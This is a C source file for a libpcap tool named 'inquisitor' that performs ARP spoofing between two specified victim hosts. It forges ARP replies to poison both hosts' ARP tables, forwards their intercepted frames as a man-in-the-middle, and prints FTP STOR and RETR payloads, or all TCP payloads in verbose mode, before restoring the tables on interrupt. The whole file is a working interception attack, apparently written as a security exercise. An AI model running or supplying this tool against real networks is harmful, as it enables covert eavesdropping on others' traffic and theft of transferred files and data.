#include <pcap/pcap.h>
#include <unistd.h>
#include <stdio.h>
#include <stdint.h>
#include <arpa/inet.h>
#include <net/ethernet.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <string.h>
#include <signal.h>
#include <sys/ioctl.h>
#include <net/if.h>
#include <net/if_arp.h>
#include <sys/socket.h>
#include <netinet/ether.h> // only in linux
#include <stdbool.h>

static pcap_t *g_handle = NULL;
volatile sig_atomic_t	g_signal = 0;
static bool g_verbose = false;

#define IP_ADDR_LEN sizeof(struct in_addr)   // 4
#define MIN_IP_HEADER sizeof(struct ip)      // 20
#define MIN_TCP_HEADER sizeof(struct tcphdr) // 20
#define ARP_PACKET_LEN (ETHER_HDR_LEN + sizeof(struct ether_arp)) // 14 + 28 = 42
#define LINUX_INTERFACE_NAME "eth0"
#define CAPTURE_TIMEOUT_MS 1000

typedef struct fwd_ctx {
    pcap_t *handle;
    u_char inq_mac[ETHER_ADDR_LEN];
    u_char src_mac[ETHER_ADDR_LEN];
    u_char targ_mac[ETHER_ADDR_LEN];
    u_char src_ip[IP_ADDR_LEN];
    u_char targ_ip[IP_ADDR_LEN];
} t_fwd_ctx;

void	sigint_handler(int sig) {
    g_signal = sig;
    pcap_breakloop(g_handle);
}

int	set_signal_handler() {
	struct sigaction	sa;

	sa.sa_handler = sigint_handler;
	sigemptyset(&sa.sa_mask);
	sa.sa_flags = 0;
	return (sigaction(SIGINT, &sa, NULL));
}

void send_arp_reply(const u_char dst_mac[ETHER_ADDR_LEN],
    const u_char src_mac[ETHER_ADDR_LEN],
    const u_char sender_ip[IP_ADDR_LEN],
    const u_char target_ip[IP_ADDR_LEN]) {
    u_char packet[ARP_PACKET_LEN] = {0};
    struct ether_header *eh= (struct ether_header *)packet;
    struct ether_arp *arp= (struct ether_arp *)(packet + ETHER_HDR_LEN);

    memcpy(eh->ether_dhost, dst_mac, ETHER_ADDR_LEN); // ethernet destination MAC (victim A)
    memcpy(eh->ether_shost, src_mac, ETHER_ADDR_LEN); // ethernet source MAC (inq_mac)
    eh->ether_type = htons(ETHERTYPE_ARP);            // ether type: ARP

    arp->ea_hdr.ar_hrd = htons(ARPHRD_ETHER);         // Ethernet (1)
    arp->ea_hdr.ar_pro = htons(ETHERTYPE_IP);         // ether type: IPV4
    arp->ea_hdr.ar_hln = ETHER_ADDR_LEN;              // MAC length
    arp->ea_hdr.ar_pln = IP_ADDR_LEN;                 // IP length
    arp->ea_hdr.ar_op = htons(ARPOP_REPLY);           // ARP reply (2)

    memcpy(arp->arp_sha, src_mac, ETHER_ADDR_LEN);    // ARP source hardware address (MAC claimed in ARP: inq_mac)
    memcpy(arp->arp_spa, sender_ip, IP_ADDR_LEN);     // ARP source protocol address (IP claimed in ARP: victim B's IP)
    memcpy(arp->arp_tha, dst_mac, ETHER_ADDR_LEN);    // ARP target hardware address
    memcpy(arp->arp_tpa, target_ip, IP_ADDR_LEN);     // ARP target protocol address (victim A's IP)

    if (pcap_sendpacket(g_handle, packet, sizeof(packet))) // returns 0 on success
        fprintf(stderr, "Couldn't send arp packet: %s\n", pcap_geterr(g_handle));
}

void send_arp_announcement(const u_char claimed_mac[ETHER_ADDR_LEN], const u_char claimed_ip[IP_ADDR_LEN]) {
    u_char bcast[ETHER_ADDR_LEN];
    memset(&bcast, 0xff, sizeof(bcast));
    send_arp_reply(bcast, claimed_mac, claimed_ip, claimed_ip);
}

/*
    Poison both directions

    NOTE: `send_arp_announcement()` was not really required for poisoning but was
    required for restoring.
*/
void poison_arp_table(const t_fwd_ctx *ctx) {
    printf("  Poisoning ARP tables...\n");
    send_arp_reply(ctx->src_mac, ctx->inq_mac, ctx->targ_ip, ctx->src_ip);
    send_arp_announcement(ctx->inq_mac, ctx->targ_ip);
    send_arp_reply(ctx->targ_mac, ctx->inq_mac, ctx->src_ip, ctx->targ_ip);
    send_arp_announcement(ctx->inq_mac, ctx->src_ip);
}

/*
    Restore poisoned arp tables both directions

    NOTE: `send_arp_announcement()` was not really required for poisoning but was
    required for restoring -> DO NOT remove it. Without it restoring was done only
    on one device.
*/
void restore_arp_table(const t_fwd_ctx *ctx) {
    printf("  Restoring ARP tables...\n");
    send_arp_reply(ctx->src_mac, ctx->targ_mac, ctx->targ_ip, ctx->src_ip);
    send_arp_announcement(ctx->targ_mac, ctx->targ_ip);
    send_arp_reply(ctx->targ_mac, ctx->src_mac, ctx->src_ip, ctx->targ_ip);
    send_arp_announcement(ctx->src_mac, ctx->src_ip);
}

void got_packet(u_char *user, const struct pcap_pkthdr *h, const u_char *bytes){
    t_fwd_ctx *ctx = (t_fwd_ctx *)user;
    if (h->caplen < ETHER_HDR_LEN + MIN_IP_HEADER)
        return ;

    /* The Ethernet header */
    const struct ether_header *ethernet = (const struct ether_header *)(bytes);

    // Check if dest is `inquisitor` and source is either of the victims
    u_char new_dst[ETHER_ADDR_LEN];
    if (memcmp(ethernet->ether_dhost, ctx->inq_mac, ETHER_ADDR_LEN))
        return ;
    if (!memcmp(ethernet->ether_shost, ctx->src_mac, ETHER_ADDR_LEN))
        memcpy(new_dst, ctx->targ_mac, ETHER_ADDR_LEN);
    else if (!memcmp(ethernet->ether_shost, ctx->targ_mac, ETHER_ADDR_LEN))
        memcpy(new_dst, ctx->src_mac, ETHER_ADDR_LEN);
    else
        return;
    // Forward packet to the correct dest
    u_char fwd[h->caplen];
    memcpy(fwd, bytes, h->caplen); // copy all bytes
    memcpy(fwd, new_dst, ETHER_ADDR_LEN); // rewrite destination MAC
    memcpy(fwd + ETHER_ADDR_LEN, ctx->inq_mac, ETHER_ADDR_LEN); // rewrite source MAC
    if (pcap_sendpacket(ctx->handle, fwd, h->caplen))  // returns 0 on success
        fprintf(stderr, "Couldn't forward packet: %s\n", pcap_geterr(ctx->handle));

    // Check iternet type
    // NOTE: not required now that filter already filters only ip packets
    uint16_t ether_type = ntohs(ethernet->ether_type);
    if (ether_type != ETHERTYPE_IP){
        printf("   * Invalid Ethernet type: %hu\n", ether_type);
        return ;
    }
    /* The IP header */
    const struct ip *ip = (const struct ip *)(bytes + ETHER_HDR_LEN);
    size_t ip_hlen = (size_t)ip->ip_hl * sizeof(uint32_t); // hl * 4
    if (ip_hlen < MIN_IP_HEADER || h->caplen < ETHER_HDR_LEN + ip_hlen) {
        printf("   * Invalid IP header length: %zu bytes\n", ip_hlen);
        return;
    }
    if (ip->ip_p != IPPROTO_TCP) {
        printf("   * Invalid IP protocol: %i\n", ip->ip_p);
        return;
    }
    if (h->caplen < ETHER_HDR_LEN + ip_hlen + MIN_TCP_HEADER) {
        printf("   * Truncated TCP header\n");
        return;
    }
    /* The TCP header */
    const struct tcphdr *tcp = (const struct tcphdr*)(bytes + ETHER_HDR_LEN + ip_hlen);
    size_t tcp_hlen = (size_t)tcp->th_off * sizeof(uint32_t); // th_off * 4
    if (tcp_hlen < MIN_TCP_HEADER || h->caplen < ETHER_HDR_LEN + ip_hlen + tcp_hlen) {
        printf("   * Invalid TCP header length: %zu bytes\n", tcp_hlen);
        return;
    }
    size_t payload_off = ETHER_HDR_LEN + ip_hlen + tcp_hlen;
    /* Packet payload */
    const char *payload = (const char *)(bytes + payload_off);
    size_t payload_len = h->caplen - payload_off;
    // print only files transmitted unless verbose
    if (g_verbose || (payload_len > 4 && (memcmp(payload, "STOR", 4) == 0 || memcmp(payload, "RETR", 4) == 0)))
        fwrite(payload, 1, payload_len, stdout);
}

/*
    NOTE: use `pcap_findalldevs()` and loop through them to find a particular device.
    Here `eth0` is hardcoded as device name as `eth0` is the primary linux interface name.
    Use en0 for macOs primary interface name
*/
pcap_t *open_session(){
    char errbuf[PCAP_ERRBUF_SIZE] = {0};

    // Open the session
    pcap_t *handle; // Session handle
    handle = pcap_open_live(LINUX_INTERFACE_NAME, BUFSIZ, 1, CAPTURE_TIMEOUT_MS, errbuf);
    if (handle == NULL){
        fprintf(stderr, "Couldn't open device %s: %s\n", LINUX_INTERFACE_NAME, errbuf);
        return NULL;
    }

    // Compile
    struct bpf_program fp = {0}; // compiled filter expression
    char filter_exp[] = "ip"; // filter expression
    if (pcap_compile(handle, &fp, filter_exp, 0, PCAP_NETMASK_UNKNOWN) == -1) {
        fprintf(stderr, "Couldn't parse filter %s: %s\n", filter_exp, pcap_geterr(handle));
        pcap_close(handle);
        return NULL;
    }

    // Apply the filter
    if (pcap_setfilter(handle, &fp) == -1){
        fprintf(stderr, "Couldn't install filter %s: %s\n", filter_exp, pcap_geterr(handle));
        pcap_freecode(&fp);
        pcap_close(handle);
        return NULL;
    }
    pcap_freecode(&fp);
    return handle;
}

/*
    Get mac address using ioctl with SIOCGIFHWADDR flag.
    Other option is to read sysfs: /sys/class/net/eth0/address .

    REF: https://stackoverflow.com/questions/1779715/how-to-get-mac-address-of-your-machine-using-a-c-program
*/
int get_mac_address(u_char mac[ETHER_ADDR_LEN]){
    struct ifreq ifr;

    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_IP);
    if (sock == -1)
        return -1;
    memset(&ifr, 0, sizeof(ifr));
    strcpy(ifr.ifr_name, LINUX_INTERFACE_NAME);
    if (ioctl(sock, SIOCGIFHWADDR, &ifr) == -1) {
        close(sock);
        return -1;
    }
    memcpy(mac, ifr.ifr_hwaddr.sa_data, ETHER_ADDR_LEN);
    close(sock);
    return 0;
}

/*
    Convert IP from presentaion to numeric, and mac address from ASCII to network.

    NOTE: ether_aton returns pointer to static buffer overwritten by next call,
    so it needs to be saved tmp and copied
*/
int ether_inet_aton(const char *ip, u_char *ip_out, const char *mac, u_char *mac_out){
    if (inet_pton(AF_INET, ip, ip_out) != 1){
        printf("Error: invalid IP address: %s\n", ip);
        return -1;
    }
    struct ether_addr *tmp = ether_aton(mac);
    if (!tmp){
        printf("Error: invalid MAC address: %s\n", mac);
        return -1;
    }
    memcpy(mac_out, tmp->ether_addr_octet, ETHER_ADDR_LEN);
    return 0;
}

int main(int ac, char **av){
    if ((ac != 5 && ac != 6) || (ac == 6 && strcmp(av[1], "-v"))){
        printf("usage: inquisitor [-v] ip_src mac_src ip_targ mac_targ\n");
        return 1;
    }
    if (ac == 6){
        g_verbose = true;
        av++;
    }
    t_fwd_ctx ctx = {0};
    if (ether_inet_aton(av[1], ctx.src_ip, av[2], ctx.src_mac) != 0
        || ether_inet_aton(av[3], ctx.targ_ip, av[4], ctx.targ_mac) != 0)
        return 1;
    if (get_mac_address(ctx.inq_mac) == -1)
        return 1;
    g_handle = open_session();
    if (!g_handle)
        return 1;
    ctx.handle = g_handle;
    if (set_signal_handler() == -1){
        perror("Error setting up signal");
        pcap_close(g_handle);
        return 1;
    }
    poison_arp_table(&ctx);
    // Grab packets in a loop
    pcap_loop(g_handle, -1, got_packet, (u_char *)&ctx);
    // if g_signal then restore ?
    restore_arp_table(&ctx);
    pcap_close(g_handle); // close session
}
